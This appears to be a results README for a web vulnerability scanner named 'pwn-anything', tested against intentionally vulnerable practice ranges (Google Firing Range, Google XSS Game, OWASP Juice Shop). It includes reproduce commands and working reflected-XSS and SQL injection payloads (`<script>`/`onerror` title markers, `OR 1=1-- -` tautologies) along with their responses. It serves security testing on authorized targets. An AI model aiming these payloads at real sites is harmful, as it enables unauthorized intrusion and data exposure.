# Field results — pwn-anything v0.3.0 on famous public ranges

**Tested 2026-12-28 (UTC)** · deterministic mode · **read-only GETs only** · no API key / no LLM planner · intentionally vulnerable practice targets (not client systems).

## 🏆 Headline: 100% detection on the known-positive cases attempted — **51 / 51**

| Public challenge set | Read-only run | Detection / result | Independent verification |
| --- | --- | --- | --- |
| **[Google Firing Range v0.48](https://public-firing-range.appspot.com/reflected/index.html)** — reflected-XSS index, Google's scanner test bed | **292 GETs** · all **46/46 query-parameter tests** | **46/46 = 100% flagged** · all `signal`: **40 medium** (38 raw unescaped HTML reflections incl. error-status pages and filtered charsets + 2 raw angle-bracket reflections in non-HTML responses) and **6 low** (1 encoded-angle marker echo + 5 URL-sink marker reflections) | Independent fresh-marker script reproduced **46/46**; Chromium executed a harmless `<script>` on the `body` sink |
| **[Google Firing Range v0.48](https://public-firing-range.appspot.com/redirect/index.html)** — redirect index | **28 GETs** | **3/3 = 100% confirmed open redirects** — two HTTP `302 Location` + one HTML meta refresh (+1 extra low reflected-input signal) | `curl -D -` independently reproduced both `Location` headers and the meta-refresh target on reserved `example.invalid` |
| **[Google XSS Game — Level 1](https://xss-game.appspot.com/level1/frame?query=hello)** | **10 GETs** | **1/1 reflected-XSS candidate** (`signal`) on `query` | Chromium: harmless `<img onerror>` changed page title to **`PAQ_XSS_GAME_PROOF_c380a3`** → real JS execution |
| **[OWASP Juice Shop v20.5.0](https://hub.docker.com/r/bkimminich/juice-shop)** — official `bkimminich/juice-shop:latest` Docker image, `/rest/products/search` | **14 GETs** | **1/1 tested SQLi vector = HIGH / confirmed** on `q` | `apple'` → HTTP 500 `SQLITE_ERROR`; equal-length `1=1` predicate → **56 products / 34,158 bytes**, `1=2` → **0 products / 30 bytes** |

**344 read-only GETs across the four final runs → 52 findings: the 51 known-positive cases detected + one additional low reflected-input signal.**

### What “100%” means

- **Detection = raised a finding on every attempted known-positive test case**, with reproducible evidence. It does **not** mean every reflection was proven executable JavaScript: reflected findings remain `signal`; two were independently executed in Chromium.
- All 46 Firing Range results are from the page's **46 query-bearing test links**. The page lists 48 links total; the other 2 (`/reflected/parameter/form` POST form and `/reflected/jsoncallback` hidden JSONP callback) are outside the read-only GET-query sweep and are **not** counted in the 46.
- These are famous intentionally vulnerable targets and a selected known-vulnerable SQLi endpoint — not an unseen benchmark, not app-wide Juice Shop coverage, not a general guarantee to pwn any site.

## Artifacts

| Target | Scanner report | Raw terminal | Independent check |
| --- | --- | --- | --- |
| Firing Range reflected | [`google-firing-range-reflected.md`](google-firing-range-reflected.md) · [`.json`](google-firing-range-reflected.json) | [`.stdout.txt`](google-firing-range-reflected.stdout.txt) | [`google-firing-range-reflected-independent-check.txt`](google-firing-range-reflected-independent-check.txt) (46/46) · [`browser proof`](google-firing-range-browser-proof.txt) |
| Firing Range redirect | [`google-firing-range-redirect.md`](google-firing-range-redirect.md) · [`.json`](google-firing-range-redirect.json) | [`.stdout.txt`](google-firing-range-redirect.stdout.txt) | `curl -D -` checks recorded below |
| Google XSS Game Level 1 | [`google-xss-game-level1.md`](google-xss-game-level1.md) · [`.json`](google-xss-game-level1.json) | [`.stdout.txt`](google-xss-game-level1.stdout.txt) | [`browser proof`](google-xss-game-level1-browser-proof.txt) |
| OWASP Juice Shop v20.5.0 | [`owasp-juice-shop-search.md`](owasp-juice-shop-search.md) · [`.json`](owasp-juice-shop-search.json) | [`.stdout.txt`](owasp-juice-shop-search.stdout.txt) | [`independent check`](owasp-juice-shop-independent-check.txt) |

### Reproduce

```bash
# 1) Google Firing Range — ALL query-parameter reflected tests (292 GETs, ~8.4 min network time)
python3 runners/pwn_anything.py 'https://public-firing-range.appspot.com/reflected/index.html' \
  --authorized --no-model --max-endpoints 60 --max-requests 360 --timeout 15 \
  --out evals/field/google-firing-range-reflected

# 2) Google Firing Range — redirect variants (28 GETs)
python3 runners/pwn_anything.py 'https://public-firing-range.appspot.com/redirect/index.html' \
  --authorized --no-model --max-requests 80 --timeout 15 \
  --out evals/field/google-firing-range-redirect

# 3) Google XSS Game — Level 1 frame (10 GETs)
python3 runners/pwn_anything.py 'https://xss-game.appspot.com/level1/frame?query=hello' \
  --authorized --no-model --max-requests 30 --timeout 15 \
  --out evals/field/google-xss-game-level1

# 4) Official OWASP Juice Shop 20.5.0 Docker image; search endpoint (14 GETs)
docker run -d --rm -p 127.0.0.1:3001:3000 bkimminich/juice-shop:latest
python3 runners/pwn_anything.py 'http://127.0.0.1:3001/rest/products/search?q=apple' \
  --authorized --no-model --max-requests 40 --timeout 20 \
  --out evals/field/owasp-juice-shop-search
```

## 1. Google Firing Range reflected XSS — 46/46 query-parameter tests flagged (100%)

The official reflected index lists 48 links / 46 query-bearing tests covering HTML contexts (body, head, title, comments, tag/attribute names, quoted/unquoted attributes, textarea, noscript, iframe, style/CSS), JavaScript contexts (assignment, eval, quoted/slash/comment strings, event handlers), URL sinks (`href`, CSS import, script src, object data/param), JSON and JSON/text content sniffing, error statuses (400/401/403/404/500), filtered charsets/strings, and one encoded reflection.

**Detection breakdown (all `signal`):**

| Strength | Count | Evidence |
| --- | ---: | --- |
| Medium — raw unescaped HTML | 38 | Harmless quote-breakout marker (or minimal tag token for filtered charsets) returned as raw `<marker>` in HTML. Includes error-status pages and filtered-string cases. |
| Medium — raw angle brackets in non-HTML response | 2 | JSON / `text/plain` response contains raw `<marker>`; content-sniffing or embedding context needed. |
| Low — encoded-angle marker echo | 1 | `/reflected/escapedparameter/js_eventhandler_unquoted/UNQUOTED_ATTRIBUTE?q`: marker echoed, angle brackets encoded; context-specific escaping/filtering still requires review. |
| Low — URL-sink marker reflection | 5 | `/reflected/url/{href,css_import,script_src,object_data,object_param}?q`: a parseable URL carrying the marker is accepted and reflected into HTML `href/src/data/value`; dangerous-scheme execution needs context review. |
| **Total** | **46** | **46 / 46 query-bearing links flagged = 100% detection** |

**Independent reproduction.** [`google-firing-range-reflected-independent-check.txt`](google-firing-range-reflected-independent-check.txt) is a separate stdlib `urllib` run (no scanner imports) that sent fresh random markers to all 46 finding locations: **46/46 confirmed**, modes `raw-angle-literal: 40`, `encoded-angles-marker-echo: 1`, `url-sink-marker-reflection: 5`, failures `[]`.

**Real browser execution (one sink).** Chromium loaded `/reflected/parameter/body?q=<script>document.title='PAQ_XSS_PROOF_bc4c16'</script>` and `document.title` changed from `Firing Range - Reflected` to **`PAQ_XSS_PROOF_bc4c16`**. See [`google-firing-range-browser-proof.txt`](google-firing-range-browser-proof.txt). The other 45 are reproducible reflection findings/signals, not each individually browser-executed.

No SQLi findings were raised on these reflected pages. Hygiene notes (missing security headers, `Google Frontend` banner) are separate and not counted.

## 2. Google Firing Range open redirects — 3/3 confirmed (100%)

| Endpoint / parameter | Mechanism | Observed evidence | Confidence |
| --- | --- | --- | --- |
| `/redirect/parameter?url` | HTTP 302 | `Location: https://example.invalid/pwn-anything-probe` | `confirmed` |
| `/redirect/parameter/NOSTARTSWITHJS?url` | HTTP 302 | same `Location` | `confirmed` |
| `/redirect/meta?q` | HTTP 200 HTML meta refresh | `<meta http-equiv=refresh content="0;https://example.invalid/pwn-anything-probe">` | `confirmed` |

Plus one extra `low / signal` reflected-input note on the meta page (marker echoed). All three intended redirect variants are confirmed using HTTP `Location` and actual meta-refresh detection for any query parameter. Reserved `example.invalid` ensures no external third party is contacted.

## 3. Google XSS Game — Level 1 (1/1, real JS execution)

`pwn-anything` flagged `query` as a reflected-XSS candidate (`medium / signal`). In a separate Chromium run, harmless `<img src=x onerror="document.title='PAQ_XSS_GAME_PROOF_c380a3'">` changed the page title to **`PAQ_XSS_GAME_PROOF_c380a3`**, confirming real JavaScript execution. Proof: [`google-xss-game-level1-browser-proof.txt`](google-xss-game-level1-browser-proof.txt). Levels 2–6 not tested.

## 4. OWASP Juice Shop v20.5.0 — tested SQLi vector HIGH confirmed

Official image: `bkimminich/juice-shop:latest`, image ID `sha256:c8288fd89be5f223479806211603c3de10c62fc650bba101772f2aef5abeef0d`, built 2026-12-19. Endpoint: `http://127.0.0.1:3001/rest/products/search?q=apple`. **14 read-only GETs, one finding: HIGH / confirmed.**

| Probe | Payload on `q` | HTTP | Response | Items |
| --- | --- | ---: | --- | ---: |
| Baseline | `apple` | 200 | JSON `status: success` | 3 |
| Quote / syntax | `apple'` | **500** | `Error: SQLITE_ERROR: near "'%'": syntax error` | — |
| Tautology | `qwerty')) OR 1=1-- -` | 200 | JSON success, 34,158 bytes | **56** |
| Contradiction | `qwerty')) OR 1=2-- -` | 200 | JSON success, 30 bytes | **0** |

Equal-length predicates differ only in `1=1` vs `1=2`; the tautology returns the full product list while contradiction returns none. Combined with reproducible DB syntax error, pwn-anything reports `HIGH / confirmed`, family `paren-comment`, `json_items_true: 56`, `json_items_false: 0`, `json_items_baseline: 3`. Independent read-only check reproduced all four outcomes: [`owasp-juice-shop-independent-check.txt`](owasp-juice-shop-independent-check.txt). Only GET requests sent; no account/login/cart/state changes. Container removed after check.

## Limits

- **Intentionally vulnerable targets.** Firing Range is a scanner test bed, XSS Game is educational, Juice Shop is intentionally insecure. Real external sanity check, not hard production/client engagements.
- **Detection ≠ exploitation for reflections.** All 46 Firing Range + 1 XSS Game reflection results are `signal`; only two sinks were independently browser-executed. One encoded-angle and five URL-sink Firing Range results are lower-confidence candidates needing context-specific payloads for exploit proof.
- **Scope of tests.** Firing Range reflected: all 46 query-bearing links, but 2 non-query cases (POST form/hidden JSONP callback) excluded from the 46 denominator. Redirect: all 3 variants. XSS Game: Level 1 only. Juice Shop: one selected known-vulnerable GET search endpoint; not an app-wide audit or unseen benchmark.
- **No LLM / no live-model accuracy claim.** Deterministic probes only; optional model planner remains untrusted and mock-tested. The other 99 prompt skills remain 🧪 Ready.
- **Point-in-time; authorized use only.** Public ranges are provided for practice/automation; keep traffic polite. Reproducibility depends on targets remaining available; official Juice Shop Docker image gives a stable local SQLi check.
